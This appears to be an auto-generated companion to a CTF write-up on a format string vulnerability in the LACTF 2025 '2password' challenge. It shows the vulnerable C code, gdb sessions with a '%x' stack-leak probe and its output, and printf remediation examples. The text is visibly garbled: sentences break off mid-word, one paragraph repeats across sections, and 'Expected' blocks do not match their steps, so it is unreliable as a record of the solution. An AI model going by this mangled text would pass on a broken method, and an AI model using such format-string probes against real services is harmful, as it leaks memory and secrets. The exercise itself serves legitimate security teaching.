# 2password

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8E02CC322F677619`
> Repository: CUCTF/ctf-writeups
> Original path: lactf-2025/pwn/2password/2password-writeup.md
> Source: https://github.com/CUCTF/ctf-writeups/blob/735ab9bae56924b6ef14323a8f57b96076d0c19c/lactf-2025/pwn/2password/2password-writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Lactf 2025
**Difficulty:** 

## Description

The 2password program is an ELF command line executable that prompts the user for a username and two separate passwords. If all three values match what is expected, the string "Access Granted" is printed. In the context of this CTF challenge, the executable is running on a remote server and can be interacted with using a TCP client like netcat. The C source code is given as part of the challenge, which tells us that the expected username is kaiphait, the first expected password is correct horse battery staple and the second password is the flag. Unfortunately, the flag is read from a text file named flag.txt, which is not given.

## Concept

The input checking logic is implemented as follows: Note that the flag is loaded from disk regardless of whether or not the input credentials are valid. We can also note something very interesting: if the credentials are invalid, printf is called with the username as the format specifier string. Since username is user input, this makes this program open to a Format String Vulnerability. Normally, the first argument passed to the printffunction is the format string, that can optionally contain format specifiers such as %d or %s which in the output are replaced by the values given by the following arguments. If, however, the number of format specifiers in the format string is larger than the n

## Objective

Reproduce the documented solution for 2password and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Vulnerability
- Exploit
- Exploit (command 2)
- Exploit (command 3)

## Tools

netcat, python, gdb, strings, file

## Phases

### analysis: Vulnerability

The input checking logic is implemented as follows: Note that the flag is loaded from disk regardless of whether or not the input credentials are valid. We can also note something very interesting: if the credentials are invalid, printf is called with the username as the format specifier string. Since username is user input, this makes this program open to a Format String Vulnerability. Normally, the first argument passed to the printffunction is the format string, that can optionally contain fo

```c
char flag[42];
 readline(flag, sizeof flag, flag_file);
 if (strcmp(username, "kaiphait") == 0 &&
     strcmp(password1, "correct horse battery staple") == 0 &&
     strcmp(password2, flag) == 0) {
   puts("Access granted");
 } else {
   printf("Incorrect password for user ");
   printf(username);
   printf("\n");
 }
```

**Expected:** output are replaced by the values given by the following arguments.

### exploitation: Exploit

Let's run the given binary in gdb to get a better understanding about how variables are laid out on the stack. I also created a file named flag.txt in the same directory with the following content: Let's see if this works on the challenge server as well.

```bash
gdb ./chall
GNU gdb (Ubuntu 12.1-0ubuntu1~22.04.2) 12.1
Copyright (C) 2022 Free Software Foundation, Inc.
License GPLv3+: GNU GPL version 3 or later 
This is free software: you are free to change and redistribute it.
There is NO WARRANTY, to the extent permitted by law.
Type "show copying" and "show warranty" for details.
This GDB was configured as "x86_64-linux-gnu".
Type "show configuration" for configuration details.
For bug reporting instructions, please see:
.
Find the GDB manual and other documentation resources online at:
    .

For help, type "help".
Type "apropos word" to search for commands related to "word"...
Reading symbols from ./chall...
(No debugging symbols found in ./chall)
(gdb) break main
Breakpoint 1 at 0x122d
(gdb) run
Starting program: /home/carl-vbn/chall
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".

Breakpoint 1, 0x000055555555522d in main ()
```

**Expected:** AAAABBBBCCCCDDDD
...
(gdb) continue
Continuing.
ffffbb90 0 f7ea1887 1c 55559890 41414141 43434343
[Inferior 1 (process 25044) exited normally]

### exploitation: Exploit (command 2)

Let's run the given binary in gdb to get a better understanding about how variables are laid out on the stack. I also created a file named flag.txt in the same directory with the following content: Let's see if this works on the challenge server as well.

Documented artifact:
(gdb) disassemble main
   ...
   0x000055555555539e :   mov    %rax,%rdi
   0x00005555555553a1 :   mov    $0x0,%eax
   0x00005555555553a6 :   call   0x555555555070 
   0x00005555555553ab :   mov    $0xa,%edi
   0x00005555555553b0 :   call   0x555555555030 
   0x00005555555553b5 :   mov    $0x0,%eax
   0x00005555555553ba :   leave
   0x00005555555553bb :   ret
End of assembler dump.
(gdb) break *0x00005555555553a6 
Breakpoint 2 at 0x5555555553a6
(gdb) continue
Continuing.
Enter username: %x %x %x %x %x %x %x
Enter password1: 1234
Enter password2: 5678
Incorrect password for user
Breakpoint 2, 0x00005555555553a6 in main ()

**Expected:** AAAABBBBCCCCDDDD
...
(gdb) continue
Continuing.
ffffbb90 0 f7ea1887 1c 55559890 41414141 43434343
[Inferior 1 (process 25044) exited normally]

### exploitation: Exploit (command 3)

Let's run the given binary in gdb to get a better understanding about how variables are laid out on the stack. I also created a file named flag.txt in the same directory with the following content: Let's see if this works on the challenge server as well.

Documented artifact:
(gdb) info reg
rax            0x0                 0
rbx            0x0                 0
rcx            0x7ffff7ea1887      140737352702087
rdx            0x0                 0
rsi            0x7fffffffbb90      140737488337808
rdi            0x7fffffffdd40      140737488346432
rbp            0x7fffffffdd80      0x7fffffffdd80
rsp            0x7fffffffdcb0      0x7fffffffdcb0
r8             0x1c                28
r9             0x555555559890      93824992254096
r10            0x55555555608d      93824992239757
r11            0x246               582
r12            0x7fffffffde98      140737488346776
r13            0x555555555229      93824992236073
r14            0x555555557dd8      93824992247256
r15            0x7ffff7ffd040      140737354125376
rip            0x5555555553a6      0x5555555553a6 
eflags         0x202               [ IF ]
cs             0x33                51
ss             0x2b                43
ds             0x0                 0
es             0x0                 0
fs             0x0                 0
gs             0x0                 0
(gdb) x/40x $sp-20
0x7fffffffdc9c: 0x00007fff      0x00000006      0x00000000      0x5555539a
0x7fffffffdcac: 0x000

**Expected:** AAAABBBBCCCCDDDD
...
(gdb) continue
Continuing.
ffffbb90 0 f7ea1887 1c 55559890 41414141 43434343
[Inferior 1 (process 25044) exited normally]

### analysis: Remediation

The simplest way to prevent this attack is to consolidate the three printf statements into one, so instead of: Generally, the first argument of printf should never be user input. If we want to print a variable string using printf, it should be done like this:

```c
printf("Incorrect password for user ");
printf(username);
printf("\n");
```

### analysis: Remediation (command 2)

The simplest way to prevent this attack is to consolidate the three printf statements into one, so instead of: Generally, the first argument of printf should never be user input. If we want to print a variable string using printf, it should be done like this:

```c
printf("Incorrect password for user %s\n", username);
```

### analysis: Remediation (command 3)

The simplest way to prevent this attack is to consolidate the three printf statements into one, so instead of: Generally, the first argument of printf should never be user input. If we want to print a variable string using printf, it should be done like this:

```c
printf("%s", variable_string); // No format specifier injection possible
```

## Source

- Repository: `CUCTF/ctf-writeups`
- Path: `lactf-2025/pwn/2password/2password-writeup.md`
- Commit: `735ab9bae56924b6ef14323a8f57b96076d0c19c`
- URL: https://github.com/CUCTF/ctf-writeups/blob/735ab9bae56924b6ef14323a8f57b96076d0c19c/lactf-2025/pwn/2password/2password-writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
